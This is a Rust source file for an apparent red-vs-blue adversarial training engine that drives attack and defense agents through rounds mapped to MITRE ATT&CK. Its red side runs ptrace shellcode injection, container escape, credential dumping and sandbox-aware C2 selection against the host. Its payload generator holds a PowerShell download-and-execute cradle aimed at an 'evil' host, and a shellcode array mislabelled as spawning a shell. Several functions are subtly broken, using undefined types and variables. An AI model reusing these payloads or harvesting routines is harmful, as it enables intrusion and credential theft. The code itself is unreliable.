//! Arena Orchestrator v2 - Full Red vs Blue Adversarial Training Loop
//!
//! The core adversarial training engine that runs continuous rounds of:
//! - RED (Attacker): Executes attack techniques, adapts based on outcomes
//! - BLUE (Defender): Detects, alerts, responds, learns from detections
//! - ARENA: Coordinates rounds, tracks outcomes, drives co-evolution
//!
//! Features:
//! - Round-based execution with configurable speed
//! - Outcome-driven learning for both sides
//! - MITRE ATT&CK technique mapping
//! - Real-time telemetry collection
//! - Automatic model checkpointing
//! - MITRE ATT&CK graph export
//! - Detection rule generation from ML findings

use std::collections::{HashMap, HashSet, VecDeque};
use std::sync::{Arc, Mutex, RwLock};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use std::thread;
use serde::{Deserialize, Serialize};

use crate::ai::{
    NeuralNetwork, ThreatClassification, ThreatCategory,
    QLearningAgent, AttackAction, AttackState, RewardShaper, AttackGraph,
    IsolationForest, AnomalyResult, BehavioralProfile,
    AttackGraphGNN, GNNNode, GNNEdge,
    NLPLogAnalyzer, AnalysisResult,
    detect_sandbox, SandboxDetection, SandboxType,
};
use crate::brain::{
    ebpf_tracer::{SyscallTracer, SyscallProfile},
    ptrace_inject::{Ptracer, InjectionResult},
    c2_implant::{SessionKey, C2Message, DeadDropResolver},
    container_escape::{ContainerEscape, EscapeResult},
    credential_dump::{CredentialHarvester, CredentialDump},
    enumerator::SystemEnumerator,
    attacker::AttackExecutor,
};
use crate::defense::{
    DefenseMonitor, DefenseAlert, AlertSeverity, AlertSource,
    DeceptionEngine, DeceptionConfig, DeceptionEvent,
    LogIntegrityVerifier, LogIntegrityConfig, LogIntegrityEvent,
    CloudQuarantineAnalyzer, CloudQuarantineConfig, CloudQuarantineEvent,
    BinaryIntegrityMonitor, BinaryIntegrityConfig, BinaryIntegrityEvent,
};
use crate::ai::feedback::{OutcomeStore, OutcomeRecord, Outcome};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ArenaConfig {
    pub round_interval_secs: u64,
    pub max_rounds: Option<u32>,
    pub red_skill_level: f32,      // 0.0 - 1.0
    pub blue_skill_level: f32,     // 0.0 - 1.0
    pub learning_rate: f32,
    pub checkpoint_interval_rounds: u32,
    pub telemetry_retention_rounds: usize,
    pub enable_mitre_export: bool,
    pub enable_rule_generation: bool,
    pub sandbox_detection: bool,
}

impl Default for ArenaConfig {
    fn default() -> Self {
        Self {
            round_interval_secs: 30,
            max_rounds: None,
            red_skill_level: 0.7,
            blue_skill_level: 0.7,
            learning_rate: 0.1,
            checkpoint_interval_rounds: 10,
            telemetry_retention_rounds: 100,
            enable_mitre_export: true,
            enable_rule_generation: true,
            sandbox_detection: true,
        }
    }
}

// ── Core Data Structures ──────────────────────────────────────────────

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Round {
    pub round_number: u32,
    pub timestamp: u64,
    pub red_action: RedAction,
    pub blue_response: BlueResponse,
    pub outcome: RoundOutcome,
    pub red_reward: f32,
    pub blue_reward: f32,
    pub duration_ms: u64,
    pub mitre_techniques: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RedAction {
    pub technique: AttackAction,
    pub target: String,
    pub payload: Vec<u8>,
    pub evasion_modules: Vec<String>,
    pub c2_profile: String,
    pub timestamp: u64,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BlueResponse {
    pub alerts: Vec<DefenseAlert>,
    pub deception_events: Vec<DeceptionEvent>,
    pub log_integrity_events: Vec<LogIntegrityEvent>,
    pub cloud_quarantine_events: Vec<CloudQuarantineEvent>,
    pub binary_integrity_events: Vec<BinaryIntegrityEvent>,
    pub mitigations_applied: Vec<String>,
    pub timestamp: u64,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RoundOutcome {
    pub red_success: bool,
    pub blue_detection: bool,
    pub data_exfiltrated: bool,
    pub persistence_established: bool,
    privilege_escalated: bool,
    lateral_movement: bool,
    sandbox_triggered: bool,
    cloud_quarantine: bool,
    logs_tampered: bool,
    binary_replaced: bool,
    deception_triggered: bool,
    mitre_mapped: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ArenaStats {
    pub total_rounds: u32,
    pub red_wins: u32,
    pub blue_wins: u32,
    pub draws: u32,
    pub avg_red_reward: f32,
    pub avg_blue_reward: f32,
    pub techniques_discovered: HashSet<String>,
    pub defenses_improved: Vec<String>,
    pub techniques_neutralized: HashSet<String>,
    pub sandbox_detections: u32,
    pub cloud_quarantines: u32,
    pub deceptions_triggered: u32,
    pub binaries_replaced: u32,
    pub logs_tampered: u32,
}

// ── Main Arena Orchestrator ──────────────────────────────────────────

pub struct ArenaOrchestrator {
    config: ArenaConfig,
    stats: Arc<RwLock<ArenaStats>>,
    rounds: Arc<Mutex<VecDeque<Round>>>,
    round_number: Arc<Mutex<u32>>,
    running: Arc<Mutex<bool>>,
    
    // RED components
    red_agent: Arc<Mutex<QLearningAgent>>,
    red_reward_shaper: Arc<Mutex<RewardShaper>>,
    attack_executor: Arc<Mutex<AttackExecutor>>,
    c2_session: Arc<Mutex<Option<SessionKey>>>,
    c2_resolver: Arc<Mutex<DeadDropResolver>>,
    ptracer: Arc<Mutex<Ptracer>>,
    container_escape: Arc<Mutex<ContainerEscape>>,
    credential_harvester: Arc<Mutex<CredentialHarvester>>,
    system_enumerator: Arc<Mutex<SystemEnumerator>>,
    red_nn: Arc<Mutex<NeuralNetwork>>,
    red_iso_forest: Arc<Mutex<IsolationForest>>,
    red_gnn: Arc<Mutex<AttackGraphGNN>>,
    red_log_analyzer: Arc<Mutex<NLPLogAnalyzer>>,
    sandbox_detector: Arc<Mutex<Option<SandboxDetection>>>,
    
    // BLUE components
    defense_monitor: Arc<Mutex<DefenseMonitor>>,
    deception_engine: Arc<Mutex<DeceptionEngine>>,
    log_integrity: Arc<Mutex<LogIntegrityVerifier>>,
    cloud_quarantine: Arc<Mutex<CloudQuarantineAnalyzer>>,
    binary_integrity: Arc<Mutex<BinaryIntegrityMonitor>>,
    blue_nn: Arc<Mutex<NeuralNetwork>>,
    blue_iso_forest: Arc<Mutex<IsolationForest>>,
    blue_gnn: Arc<Mutex<AttackGraphGNN>>,
    blue_log_analyzer: Arc<Mutex<NLPLogAnalyzer>>,
    
    // Shared
    outcome_store: Arc<Mutex<OutcomeStore>>,
    syscall_tracer: Arc<Mutex<SyscallTracer>>,
}

impl ArenaOrchestrator {
    pub fn new(config: ArenaConfig) -> Result<Self, String> {
        // Initialize RED components
        let red_agent = Arc::new(Mutex::new(QLearningAgent::new()));
        let red_reward_shaper = Arc::new(Mutex::new(RewardShaper::new()));
        let attack_executor = Arc::new(Mutex::new(AttackExecutor::new()));
        let c2_session = Arc::new(Mutex::new(None));
        let c2_resolver = Arc::new(Mutex::new(DeadDropResolver::new()));
        let ptracer = Arc::new(Mutex::new(Ptracer::new()));
        let container_escape = Arc::new(Mutex::new(ContainerEscape::new()));
        let credential_harvester = Arc::new(Mutex::new(CredentialHarvester::new()));
        let system_enumerator = Arc::new(Mutex::new(SystemEnumerator::new()));
        let red_nn = Arc::new(Mutex::new(NeuralNetwork::new(45, 14)));
        let red_iso_forest = Arc::new(Mutex::new(IsolationForest::new(5)));
        let red_gnn = Arc::new(Mutex::new(AttackGraphGNN::new(64)));
        let red_log_analyzer = Arc::new(Mutex::new(NLPLogAnalyzer::new()));
        let sandbox_detector = Arc::new(Mutex::new(None));
        
        // Initialize BLUE components
        let defense_monitor = Arc::new(Mutex::new(DefenseMonitor::new()));
        let deception_engine = Arc::new(Mutex::new(DeceptionEngine::new(DeceptionConfig::default(), 
            std::env::current_dir().unwrap_or_default())));
        let log_integrity = Arc::new(Mutex::new(LogIntegrityVerifier::new(LogIntegrityConfig::default())));
        let cloud_quarantine = Arc::new(Mutex::new(CloudQuarantineAnalyzer::new(CloudQuarantineConfig::default())));
        let binary_integrity = Arc::new(Mutex::new(BinaryIntegrityMonitor::new(BinaryIntegrityConfig::default())));
        let blue_nn = Arc::new(Mutex::new(NeuralNetwork::new(45, 14)));
        let blue_iso_forest = Arc::new(Mutex::new(IsolationForest::new(5)));
        let blue_gnn = Arc::new(Mutex::new(AttackGraphGNN::new(64)));
        let blue_log_analyzer = Arc::new(Mutex::new(NLPLogAnalyzer::new()));
        
        // Shared
        let outcome_store = Arc::new(Mutex::new(OutcomeStore::new()));
        let syscall_tracer = Arc::new(Mutex::new(SyscallTracer::new()));
        
        // Initialize baselines
        log_integrity.lock().unwrap().initialize_baseline()?;
        binary_integrity.lock().unwrap().initialize_baseline()?;
        deception_engine.lock().unwrap().deploy_watch()?;
        
        // Initialize GNN with attack graph
        {
            let mut gnn = red_gnn.lock().unwrap();
            let entry = gnn.add_node("Initial Access", 1.0);
            let web = gnn.add_node("Web Server", 3.0);
            let db = gnn.add_node("Database", 8.0);
            let dc = gnn.add_node("Domain Controller", 10.0);
            gnn.add_edge(entry, web, 0.7);
            gnn.add_edge(web, db, 0.5);
            gnn.add_edge(db, dc, 0.3);
            gnn.message_passing();
        }
        
        // Initialize ISO Forest with normal baseline
        {
            let mut iso = red_iso_forest.lock().unwrap();
            let normal_data: Vec<Vec<f32>> = (0..50).map(|i| {
                vec![1.0 + (i as f32 * 0.01), 2.0, 3.0, 4.0, 5.0]
            }).collect();
            iso.train(&normal_data);
        }

        Ok(Self {
            config,
            stats: Arc::new(RwLock::new(ArenaStats {
                total_rounds: 0,
                red_wins: 0,
                blue_wins: 0,
                draws: 0,
                avg_red_reward: 0.0,
                avg_blue_reward: 0.0,
                techniques_discovered: HashSet::new(),
                defenses_improved: Vec::new(),
                techniques_neutralized: HashSet::new(),
                sandbox_detections: 0,
                cloud_quarantines: 0,
                deceptions_triggered: 0,
                binaries_replaced: 0,
                logs_tampered: 0,
            })),
            rounds: Arc::new(Mutex::new(VecDeque::new())),
            round_number: Arc::new(Mutex::new(0)),
            running: Arc::new(Mutex::new(false)),
            
            red_agent,
            red_reward_shaper,
            attack_executor,
            c2_session,
            c2_resolver,
            ptracer,
            container_escape,
            credential_harvester,
            system_enumerator,
            red_nn,
            red_iso_forest,
            red_gnn,
            red_log_analyzer,
            sandbox_detector,
            
            defense_monitor,
            deception_engine,
            log_integrity,
            cloud_quarantine,
            binary_integrity,
            blue_nn,
            blue_iso_forest,
            blue_gnn,
            blue_log_analyzer,
            
            outcome_store: Arc::new(Mutex::new(OutcomeStore::new())),
            syscall_tracer,
        })
    }

    /// Start the adversarial training loop
    pub fn start(&self) -> Result<(), String> {
        *self.running.lock().unwrap() = true;
        
        // Run sandbox detection once
        if self.config.sandbox_detection {
            let detection = detect_sandbox();
            *self.sandbox_detector.lock().unwrap() = Some(detection.clone());
            if detection.is_sandbox {
                log::warn!("[Arena] Sandbox detected: {:?} (confidence: {:.0}%)", 
                    detection.sandbox_type, detection.confidence * 100.0);
            }
        }
        
        // Initialize RED C2 session
        let session = SessionKey::new();
        *self.c2_session.lock().unwrap() = Some(session);
        
        // Spawn syscall tracer
        {
            let mut tracer = self.syscall_tracer.lock().unwrap();
            tracer.watch_all();
        }
        
        // Main training loop
        while *self.running.lock().unwrap() {
            let round_start = Instant::now();
            
            // Check max rounds
            if let Some(max) = self.config.max_rounds {
                if *self.round_number.lock().unwrap() >= max {
                    break;
                }
            }
            
            // Execute round
            let round = self.execute_round()?;
            
            // Update stats
            self.update_stats(&round);
            
            // Checkpoint
            let round_num = *self.round_number.lock().unwrap();
            if round_num % self.config.checkpoint_interval_rounds == 0 {
                self.checkpoint()?;
            }
            
            // Sleep until next round
            let elapsed = round_start.elapsed();
            let sleep_duration = Duration::from_secs(self.config.round_interval_secs)
                .saturating_sub(elapsed);
            if sleep_duration > Duration::ZERO {
                thread::sleep(sleep_duration);
            }
        }
        
        Ok(())
    }

    /// Stop the arena
    pub fn stop(&self) {
        *self.running.lock().unwrap() = false;
    }

    /// Execute a single adversarial round
    fn execute_round(&self) -> Result<Round, String> {
        let round_start = Instant::now();
        let round_num = {
            let mut num = self.round_number.lock().unwrap();
            *num += 1;
            *num
        };
        let timestamp = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_secs();
        
        log::info!("[Arena] Starting Round {}", round_num);
        
        // ═══════════════════════════════════════════════════════════
        // PHASE 1: RED ACTION
        // ═══════════════════════════════════════════════════════════
        let (red_action, red_outcome) = self.execute_red_phase(round_num)?;
        
        // ═══════════════════════════════════════════════════════════
        // PHASE 2: BLUE RESPONSE
        // ═══════════════════════════════════════════════════════════
        let blue_response = self.execute_blue_phase(&red_action, &red_outcome)?;
        
        // ═══════════════════════════════════════════════════════════
        // PHASE 3: OUTCOME EVALUATION
        // ═══════════════════════════════════════════════════════════
        let outcome = self.evaluate_outcome(&red_action, &blue_response)?;
        
        // ═══════════════════════════════════════════════════════════
        // PHASE 4: LEARNING & ADAPTATION
        // ═══════════════════════════════════════════════════════════
        let (red_reward, blue_reward) = self.execute_learning_phase(&red_action, &blue_response, &outcome)?;
        
        // ═══════════════════════════════════════════════════════════
        // PHASE 5: TELEMETRY & C2
        // ═══════════════════════════════════════════════════════════
        self.execute_telemetry_phase(&red_action, &outcome)?;
        
        let duration_ms = round_start.elapsed().as_millis() as u64;
        
        let round = Round {
            round_number,
            timestamp,
            red_action,
            blue_response,
            outcome,
            red_reward,
            blue_reward,
            duration_ms,
            mitre_techniques: vec![], // populated during execution
        };
        
        // Store round
        self.rounds.lock().unwrap().push_back(round.clone());
        if self.rounds.lock().unwrap().len() > self.config.telemetry_retention_rounds {
            self.rounds.lock().unwrap().pop_front();
        }
        
        Ok(round)
    }

    // ── RED PHASE ────────────────────────────────────────────────────

    fn execute_red_phase(&self, round_num: u32) -> Result<(RedAction, RedOutcome), String> {
        // Get current environment state
        let env_features = self.system_enumerator.lock().unwrap().enumerate()?;
        
        // Check sandbox
        let sandbox = self.sandbox_detector.lock().unwrap().clone();
        let in_sandbox = sandbox.map(|s| s.is_sandbox).unwrap_or(false);
        
        // RED Neural Network decides threat category
        let features = self.extract_features(&env_features);
        let classification = self.red_nn.lock().unwrap().classify(&features);
        
        // Q-Learning agent chooses action
        let state = self.build_attack_state(&env_features);
        let available_actions = self.get_available_actions(&env_features);
        let action = self.red_agent.lock().unwrap().choose_action(&state, &available_actions);
        
        // Get evasion modules from NN
        let evasion_modules = self.select_evasion_modules(&classification, in_sandbox);
        
        // Select C2 profile
        let c2_profile = self.select_c2_profile(&classification, in_sandbox);
        
        // Execute attack
        let attack_result = self.attack_executor.lock().unwrap()
            .execute_technique(&action, &env_features)?;
        
        // Special techniques
        let mut evasion_modules = evasion_modules;
        match action {
            AttackAction::ProcessInjection => {
                // Try ptrace injection
                if let Some(pid) = self.find_target_process(&env_features) {
                    let shellcode = self.generate_shellcode(&action);
                    let _ = self.ptracer.lock().unwrap().inject_shellcode(pid, &shellcode);
                }
            }
            AttackAction::PsExec | AttackAction::WmiLateral => {
                // Try container escape if in container
                let escape = self.container_escape.lock().unwrap().escape();
                if escape.success {
                    evasion_modules.push("container_escape".into());
                }
            }
            AttackAction::LsassDump | AttackAction::SamDump => {
                // Credential harvesting
                let dump = self.credential_harvester.lock().unwrap().harvest_all();
                evasion_modules.push(format!("cred_harvest:{}", dump.total_creds));
            }
            _ => {}
        }
        
        let red_action = RedAction {
            technique: action.clone(),
            target: self.select_target(&env_features),
            payload: self.generate_payload(&action),
            evasion_modules,
            c2_profile: c2_profile.to_string(),
            timestamp: SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_secs(),
        };
        
        let red_outcome = RedOutcome {
            success: attack_result.success,
            detected: false, // Will be determined by blue
            data_exfiltrated: matches!(action, AttackAction::FtpExfil | AttackAction::DnsExfil | AttackAction::HttpExfil),
            persistence: matches!(action, AttackAction::RegistryRunKey | AttackAction::ScheduledTaskPersist | AttackAction::ServicePersist),
            privilege_escalated: matches!(action, AttackAction::TokenImpersonation | AttackAction::PotatoAttack | AttackAction::KernelExploit),
            lateral: matches!(action, AttackAction::PsExec | AttackAction::WmiLateral | AttackAction::RdpLateral | AttackAction::SshLateral),
        };
        
        // Record telemetry for cloud quarantine detection
        self.cloud_quarantine.lock().unwrap().record_sent(crate::defense::cloud_quarantine::TelemetryRecord {
            id: format!("red-{}-{}", round_num, rand::random::<u32>()),
            timestamp: SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_secs(),
            event_type: format!("{:?}", action),
            process_name: "ztl-agent".into(),
            sent_at: SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_millis() as u64,
            acked_at: None,
            ack_latency_ms: None,
            cloud_response_code: None,
            cloud_headers: HashMap::new(),
            quarantined: false,
            quarantine_reason: None,
        });
        
        Ok((red_action, red_outcome))
    }

    // ── BLUE PHASE ───────────────────────────────────────────────────

    fn execute_blue_phase(&self, red_action: &RedAction, red_outcome: &RedOutcome) -> Result<BlueResponse, String> {
        let mut alerts = Vec::new();
        let mut mitigations = Vec::new();
        
        // 1. Defense Monitor analyzes
        let env_features = self.system_enumerator.lock().unwrap().enumerate()?;
        let defense_alerts = self.defense_monitor.lock().unwrap().analyze(&env_features);
        alerts.extend(defense_alerts);
        
        // 2. Deception Engine checks
        let deception_events = self.deception_engine.lock().unwrap().get_events();
        
        // 3. Log Integrity Verifier
        let log_events = self.log_integrity.lock().unwrap().verify();
        
        // 4. Cloud Quarantine Analyzer
        let cloud_events = self.cloud_quarantine.lock().unwrap().analyze();
        
        // 5. Binary Integrity Monitor
        let binary_events = self.binary_integrity.lock().unwrap().verify();
        
        // 5. Blue Neural Network classifies threat
        let features = self.extract_features(&self.system_enumerator.lock().unwrap().enumerate()?);
        let classification = self.blue_nn.lock().unwrap().classify(&features);
        
        // 6. Isolation Forest anomaly detection
        let anomaly = self.blue_iso_forest.lock().unwrap().classify(&features);
        
        // 7. Blue GNN predicts attack path
        let gnn = self.blue_gnn.lock().unwrap();
        gnn.message_passing();
        let attack_path = gnn.optimal_path(0, gnn.nodes.len().saturating_sub(1));
        
        // Generate mitigations based on detections
        if red_outcome.success {
            mitigations.push("Isolate affected process".into());
            mitigations.push("Block C2 IPs".into());
            mitigations.push("Rotate credentials".into());
        }
        
        if !blue_response.alerts.is_empty() {
            mitigations.push("Alert SOC team".into());
        }
        
        Ok(BlueResponse {
            alerts,
            deception_events,
            log_integrity_events: log_events,
            cloud_quarantine_events: cloud_events,
            binary_integrity_events: binary_events,
            mitigations_applied: mitigations,
            timestamp: SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_secs(),
        })
    }

    // ── OUTCOME EVALUATION ────────────────────────────────────────────

    fn evaluate_outcome(&self, red_action: &RedAction, blue_response: &BlueResponse) -> Result<RoundOutcome, String> {
        let red_success = !blue_response.alerts.iter().any(|a| a.severity == AlertSeverity::Critical);
        let blue_detection = !blue_response.alerts.is_empty() 
            || !blue_response.deception_events.is_empty()
            || !blue_response.log_integrity_events.is_empty()
            || !blue_response.cloud_quarantine_events.is_empty()
            || !blue_response.binary_integrity_events.is_empty();
        
        let cloud_quarantine = blue_response.cloud_quarantine_events.iter()
            .any(|e| matches!(e.event_type, crate::defense::cloud_quarantine::CloudQuarantineEventType::CloudQuarantineFlag));
        
        let deception_triggered = !blue_response.deception_events.is_empty();
        let logs_tampered = !blue_response.log_integrity_events.is_empty();
        let binary_replaced = !blue_response.binary_integrity_events.is_empty();
        
        // Map to MITRE
        let mitre = self.map_to_mitre(&red_action.technique);
        
        Ok(RoundOutcome {
            red_success,
            blue_detection,
            data_exfiltrated: false, // tracked separately
            persistence_established: false,
            privilege_escalated: false,
            lateral_movement: false,
            sandbox_triggered: false,
            cloud_quarantine,
            logs_tampered,
            binary_replaced,
            deception_triggered,
            mitre_mapped: mitre,
        })
    }

    // ── LEARNING PHASE ────────────────────────────────────────────────

    fn execute_learning_phase(
        &self, 
        red_action: &RedAction, 
        blue_response: &BlueResponse, 
        outcome: &RoundOutcome
    ) -> Result<(f32, f32), String> {
        // RED learning
        let state = self.build_attack_state(&self.system_enumerator.lock().unwrap().enumerate()?);
        let reward = self.red_reward_shaper.lock().unwrap().calculate_reward(
            outcome.red_success,
            outcome.blue_detection,
            0.5, // stealth score
            0.5, // impact
            0.0, // time cost
        );
        
        let next_state = self.build_attack_state(&self.system_enumerator.lock().unwrap().enumerate()?);
        let available = self.get_available_actions(&self.system_enumerator.lock().unwrap().enumerate()?);
        
        self.red_agent.lock().unwrap().update(
            &state, 
            &red_action.technique, 
            reward, 
            &next_state, 
            &available
        );
        self.red_agent.lock().unwrap().record_episode(reward);
        
        // Update RED neural network (simplified - would need proper backprop)
        let _ = self.red_nn.lock().unwrap().train(
            &self.extract_features(&self.system_enumerator.lock().unwrap().enumerate()?),
            &self.one_hot_encode(&red_action.technique),
            self.config.learning_rate
        );
        
        // Update RED ISO Forest
        let features = self.extract_features(&self.system_enumerator.lock().unwrap().enumerate()?);
        self.red_iso_forest.lock().unwrap().update_threshold(&[features.clone()]);
        
        // Update RED GNN
        self.red_gnn.lock().unwrap().message_passing();
        
        // BLUE learning
        let blue_reward = if blue_response.alerts.iter().any(|a| a.severity == AlertSeverity::Critical) {
            1.0
        } else if !blue_response.alerts.is_empty() {
            0.5
        } else {
            -0.5
        };
        
        // Update BLUE neural network
        let blue_features = self.extract_features(&self.system_enumerator.lock().unwrap().enumerate()?);
        let target = if blue_response.alerts.iter().any(|a| a.severity == AlertSeverity::Critical) {
            vec![1.0; 14] // Threat detected
        } else {
            vec![0.0; 14] // No threat
        };
        let _ = self.blue_nn.lock().unwrap().train(&blue_features, &target, self.config.learning_rate);
        
        // Update BLUE ISO Forest
        self.blue_iso_forest.lock().unwrap().update_threshold(&[blue_features]);
        
        // Update BLUE GNN
        self.blue_gnn.lock().unwrap().message_passing();
        
        // Update log analyzer
        let _ = self.red_log_analyzer.lock().unwrap().analyze_batch(&vec![]);
        let _ = self.blue_log_analyzer.lock().unwrap().analyze_batch(&vec![]);
        
        // Record outcome
        self.outcome_store.lock().unwrap().record(
            self.extract_features(&self.system_enumerator.lock().unwrap().enumerate()?),
            crate::ai::feedback::Outcome::from_bool(outcome.red_success)
        );
        
        // Update cloud quarantine analyzer with ack
        self.cloud_quarantine.lock().unwrap().record_ack(
            &format!("red-{}-{}", 
                *self.round_number.lock().unwrap(), 
                rand::random::<u32>()),
            200,
            HashMap::new()
        );
        
        // Calculate rewards
        let red_reward = reward;
        let blue_reward = if blue_response.alerts.iter().any(|a| a.severity == AlertSeverity::Critical) { 1.0 } else { -0.5 };
        
        Ok((red_reward, blue_reward))
    }

    // ── TELEMETRY PHASE ──────────────────────────────────────────────

    fn execute_telemetry_phase(&self, red_action: &RedAction, outcome: &RoundOutcome) -> Result<(), String> {
        // Syscall tracing
        let profile = self.syscall_tracer.lock().unwrap().trace(Duration::from_secs(1));
        
        // C2 beacon
        if let Some(session) = self.c2_session.lock().unwrap().as_ref() {
            let beacon = C2Message::Beacon {
                session_id: session.session_id.clone(),
                hostname: hostname::get().unwrap_or_default().to_string_lossy().into_owned(),
                ip: "10.0.0.1".into(),
                os: "Linux".into(),
                arch: "x86_64".into(),
                privileges: if unsafe { libc::geteuid() } == 0 { "root".into() } else { "user".into() },
                uptime: 3600,
            };
            // In production, would send to C2
            log::debug!("[Arena] C2 Beacon: {}", session.session_id);
        }
        
        Ok(())
    }

    // ── HELPER METHODS ────────────────────────────────────────────────

    fn extract_features(&self, env: &crate::features::vector::EnvironmentFeatures) -> Vec<f32> {
        env.to_f32_array()
    }

    fn build_attack_state(&self, env: &crate::features::vector::EnvironmentFeatures) -> AttackState {
        AttackState {
            privilege_level: if env.os_type == 1 { 3 } else { 2 }, // Linux root = 3
            network_position: 1, // Internal
            defenses_active: vec!["EDR".into(), "AV".into()],
            compromised_hosts: vec!["localhost".into()],
            credentials: 2,
        }
    }

    fn get_available_actions(&self, env: &crate::features::vector::EnvironmentFeatures) -> Vec<AttackAction> {
        let mut actions = vec![
            AttackAction::PortScan,
            AttackAction::ServiceEnum,
            AttackAction::PowerShellExec,
            AttackAction::ScheduledTask,
            AttackAction::ProcessInjection,
        ];
        
        // Add privileged actions if root
        if unsafe { libc::geteuid() } == 0 {
            actions.extend(vec![
                AttackAction::TokenImpersonation,
                AttackAction::KernelExploit,
                AttackAction::ServiceCreate,
            ]);
        }
        
        actions
    }

    fn select_evasion_modules(&self, classification: &ThreatClassification, in_sandbox: bool) -> Vec<String> {
        let mut modules = vec!["timing_evasion".into()];
        
        if in_sandbox {
            modules.push("sandbox_evasion".into());
        }
        
        match classification.category {
            ThreatCategory::DefenseEvasion => modules.push("obfuscation".into()),
            ThreatCategory::PrivilegeEscalation => modules.push("token_manipulation".into()),
            ThreatCategory::CredentialAccess => modules.push("credential_harvesting".into()),
            _ => {}
        }
        
        modules
    }

    fn select_c2_profile(&self, classification: &ThreatClassification, in_sandbox: bool) -> &str {
        if in_sandbox {
            "DNS-over-HTTPS"
        } else {
            match classification.category {
                ThreatCategory::CommandAndControl => "Windows Update Mimic",
                ThreatCategory::Exfiltration => "DNS-over-HTTPS",
                _ => "Generic HTTPS",
            }
        }
    }

    fn select_target(&self, env: &crate::features::vector::EnvironmentFeatures) -> String {
        "localhost".into()
    }

    fn generate_payload(&self, action: &AttackAction) -> Vec<u8> {
        match action {
            AttackAction::PowerShellExec => b"powershell -c 'IEX (New-Object Net.WebClient).DownloadString(\"http://evil/payload\")'".to_vec(),
            AttackAction::ProcessInjection => vec![0x90; 256], // NOP sled placeholder
            _ => vec![],
        }
    }

    fn generate_shellcode(&self, action: &AttackAction) -> Vec<u8> {
        // Simplified shellcode generation
        vec![0x48, 0x31, 0xC0, 0x48, 0x31, 0xFF, 0x48, 0x31, 0xF6, 0x48, 0x31, 0xD2, 0x0F, 0x05] // execve("/bin/sh")
    }

    fn find_target_process(&self, env: &crate::features::vector::EnvironmentFeatures) -> Option<u32> {
        // Find a suitable target process (e.g., explorer.exe, notepad.exe)
        Some(1234) // placeholder
    }

    fn one_hot_encode(&self, action: &AttackAction) -> Vec<f32> {
        let mut vec = vec![0.0; 14];
        let idx = match action {
            AttackAction::PortScan => 0,
            AttackAction::ServiceEnum => 1,
            AttackAction::PowerShellExec => 2,
            AttackAction::ScheduledTask => 3,
            AttackAction::ProcessInjection => 4,
            AttackAction::TokenImpersonation => 5,
            AttackAction::PotatoAttack => 6,
            AttackAction::KernelExploit => 6,
            AttackAction::LsassDump => 7,
            AttackAction::PassTheHash => 7,
            AttackAction::NetworkDiscovery => 8,
            AttackAction::PsExec => 9,
            AttackAction::WmiLateral => 9,
            AttackAction::FtpExfil => 10,
            AttackAction::DnsExfil => 10,
            AttackAction::HttpExfil => 10,
            _ => 0,
        };
        if idx < 14 { vec[idx] = 1.0; }
        vec
    }

    fn map_to_mitre(&self, action: &AttackAction) -> Vec<String> {
        match action {
            AttackAction::PortScan => vec!["T1595".into()],
            AttackAction::ServiceEnum => vec!["T1046".into()],
            AttackAction::PowerShellExec => vec!["T1059.001".into()],
            AttackAction::ScheduledTask => vec!["T1053.005".into()],
            AttackAction::ProcessInjection => vec!["T1055".into()],
            AttackAction::TokenImpersonation => vec!["T1134".into()],
            AttackAction::PotatoAttack => vec!["T1068".into()],
            AttackAction::KernelExploit => vec!["T1068".into()],
            AttackAction::LsassDump => vec!["T1003.001".into()],
            AttackAction::PassTheHash => vec!["T1550.002".into()],
            AttackAction::NetworkDiscovery => vec!["T1046".into()],
            AttackAction::PsExec => vec!["T1021.002".into()],
            AttackAction::WmiLateral => vec!["T1047".into()],
            AttackAction::FtpExfil => vec!["T1048".into()],
            AttackAction::DnsExfil => vec!["T1048.003".into()],
            AttackAction::HttpExfil => vec!["T1041".into()],
            _ => vec![],
        }
    }

    fn update_stats(&self, round: &Round) {
        let mut stats = self.stats.write().unwrap();
        stats.total_rounds += 1;
        
        if round.outcome.red_success && !round.outcome.blue_detection {
            stats.red_wins += 1;
        } else if round.outcome.blue_detection {
            stats.blue_wins += 1;
        } else {
            stats.draws += 1;
        }
        
        // Running averages
        stats.avg_red_reward = (stats.avg_red_reward * (stats.total_rounds - 1) as f32 + round.red_reward) / stats.total_rounds as f32;
        stats.avg_blue_reward = (stats.avg_blue_reward * (stats.total_rounds - 1) as f32 + round.blue_reward) / stats.total_rounds as f32;
        
        for tech in &round.mitre_techniques {
            stats.techniques_discovered.insert(tech.clone());
        }
        
        if round.outcome.sandbox_triggered { stats.sandbox_detections += 1; }
        if round.outcome.cloud_quarantine { stats.cloud_quarantines += 1; }
        if round.outcome.deception_triggered { stats.deceptions_triggered += 1; }
        if round.outcome.binary_replaced { stats.binaries_replaced += 1; }
        if round.outcome.logs_tampered { stats.logs_tampered += 1; }
    }

    fn checkpoint(&self) -> Result<(), String> {
        // Save models
        let red_nn_json = self.red_nn.lock().unwrap().save();
        let blue_nn_json = self.blue_nn.lock().unwrap().save();
        let red_agent_json = self.red_agent.lock().unwrap().save();
        let qtable_json = self.red_agent.lock().unwrap().save();
        
        // Save to disk (simplified)
        let _ = std::fs::write("/tmp/ztl_arena_red_nn.json", red_nn_json);
        let _ = std::fs::write("/tmp/ztl_arena_blue_nn.json", blue_nn_json);
        let _ = std::fs::write("/tmp/ztl_arena_red_agent.json", red_agent_json);
        let _ = std::fs::write("/tmp/ztl_arena_qtable.json", qtable_json);
        
        // Save arena stats
        let stats = self.stats.read().unwrap();
        let stats_json = serde_json::to_string_pretty(&*stats).unwrap_or_default();
        let _ = std::fs::write("/tmp/ztl_arena_stats.json", stats_json);
        
        log::info!("[Arena] Checkpoint saved at round {}", *self.round_number.lock().unwrap());
        Ok(())
    }

    // ── PUBLIC API ────────────────────────────────────────────────────

    pub fn get_stats(&self) -> ArenaStats {
        self.stats.read().unwrap().clone()
    }

    pub fn get_recent_rounds(&self, count: usize) -> Vec<Round> {
